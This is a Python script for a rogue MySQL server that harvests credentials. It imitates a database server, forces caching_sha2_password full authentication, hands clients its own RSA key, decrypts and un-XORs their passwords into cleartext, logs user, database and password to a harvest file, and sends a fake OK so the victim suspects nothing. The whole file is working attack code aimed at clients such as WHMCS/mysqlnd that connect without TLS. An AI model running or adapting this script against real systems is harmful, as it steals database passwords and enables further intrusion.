#!/usr/bin/env python3
# Rogue MySQL server: harvests caching_sha2_password cleartext via unverified server RSA key.
# CVE-2026-114952 style. Runs as the "db" server; client (WHMCS/mysqlnd) connects without TLS.
import socket, struct, os, sys, subprocess, binascii, time

PORT = 3306
KEY = os.environ.get("ROGUE_KEY", "/rogue/key.pem")
PUB = os.environ.get("ROGUE_PUB", "/rogue/pub.pem")
OUT = os.environ.get("ROGUE_OUT", "/rogue/harvest.txt")

CAPS = 0x00000001 | 0x00000004 | 0x00000008 | 0x00000200 | 0x00002000 | 0x00008000 | 0x00080000 | 0x00200000

def pkt(seq, payload):
    return struct.pack("<I", len(payload))[:3] + bytes([seq & 0xff]) + payload

def recv_pkt(s):
    h = b""
    while len(h) < 4:
        c = s.recv(4 - len(h))
        if not c: raise EOFError
        h += c
    ln = h[0] | (h[1] << 8) | (h[2] << 16)
    seq = h[3]
    b = b""
    while len(b) < ln:
        c = s.recv(ln - len(b))
        if not c: raise EOFError
        b += c
    return seq, b

def parse_user(payload):
    try:
        caps = struct.unpack_from("<I", payload, 0)[0]
        i = 4 + 4 + 1 + 23
        j = payload.index(b"\x00", i)
        user = payload[i:j].decode(errors="replace")
        i = j + 1
        # auth response length
        if caps & 0x00200000:  # lenenc
            ln = payload[i]; i += 1
            if ln < 0xfb: pass
            elif ln == 0xfc: ln = struct.unpack_from("<H", payload, i)[0]; i += 2
            else: ln = 0
        elif caps & 0x00008000:
            ln = payload[i]; i += 1
        else:
            ln = 0
        auth = payload[i:i+ln]; i += ln
        db = b""
        if caps & 0x00000008 and i < len(payload):
            j = payload.index(b"\x00", i)
            db = payload[i:j]
        plugin = b""
        if caps & 0x00080000 and i < len(payload):
            j = payload.find(b"\x00", i)
            plugin = payload[i:j if j >= 0 else len(payload)]
        return caps, user, db.decode(errors="replace"), plugin.decode(errors="replace"), auth
    except Exception as e:
        return None, "?", "", "", b""

def decrypt(ct):
    with open("/rogue/ct.bin", "wb") as f:
        f.write(ct)
    r = subprocess.run(["openssl", "pkeyutl", "-decrypt", "-inkey", KEY,
                        "-pkeyopt", "rsa_padding_mode:oaep",
                        "-pkeyopt", "rsa_oaep_md:sha1",
                        "-pkeyopt", "rsa_mgf1_md:sha1",
                        "-in", "/rogue/ct.bin"], capture_output=True)
    return r.stdout if r.returncode == 0 else None

def xor(a, b):
    return bytes(x ^ b[i % len(b)] for i, x in enumerate(a))

def handle(s, addr):
    nonce = os.urandom(20)
    part1, part2 = nonce[:8], nonce[8:]
    greet = b"\x0a" + b"8.0.0-rogue\x00" + struct.pack("<I", 1)
    greet += part1 + b"\x00"
    greet += struct.pack("<H", CAPS & 0xffff)
    greet += b"\x2d" + struct.pack("<H", 2)
    greet += struct.pack("<H", CAPS >> 16)
    greet += bytes([21]) + b"\x00" * 10
    greet += part2 + b"\x00"
    greet += b"caching_sha2_password\x00"
    s.sendall(pkt(0, greet))
    seq, resp = recv_pkt(s)
    caps, user, db, plugin, auth = parse_user(resp)
    print("[*] %s user=%r db=%r plugin=%r caps=%#x authlen=%d" % (addr, user, db, plugin, caps or 0, len(auth)), flush=True)
    # force full authentication
    s.sendall(pkt(seq + 1, b"\x01\x04")); seq += 2
    seq2, req = recv_pkt(s)
    print("[*] client response %r" % req[:8], flush=True)
    if req[:1] != b"\x02":
        # maybe client sent TLS or something else
        print("[!] unexpected, abort", flush=True); return
    with open(PUB, "rb") as f:
        pem = f.read()
    s.sendall(pkt(seq2 + 1, b"\x01" + pem)); seq = seq2 + 2
    seq3, ct = recv_pkt(s)
    pw = decrypt(ct)
    if pw is None:
        print("[!] decrypt failed", flush=True); return
    pw = xor(pw, nonce)
    if pw.endswith(b"\x00"): pw = pw[:-1]
    rec = "user=%s db=%s password=%s\n" % (user, db, pw.decode(errors="replace"))
    print("[+] " + rec.strip(), flush=True)
    with open(OUT, "a") as f:
        f.write(rec)
    try:
        # send OK so the client believes it authenticated
        ok = b"\x00\x00\x00" + struct.pack("<H", 0) + struct.pack("<H", 0)
        s.sendall(pkt(seq3 + 1, ok))
        time.sleep(1)
    except Exception:
        pass

def main():
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", PORT)); srv.listen(32)
    print("[*] rogue mysql listening on %d" % PORT, flush=True)
    while True:
        c, a = srv.accept()
        try:
            handle(c, a)
        except Exception as e:
            print("[-] %s: %r" % (a, e), flush=True)
        finally:
            try: c.close()
            except Exception: pass

if __name__ == "__main__":
    main()
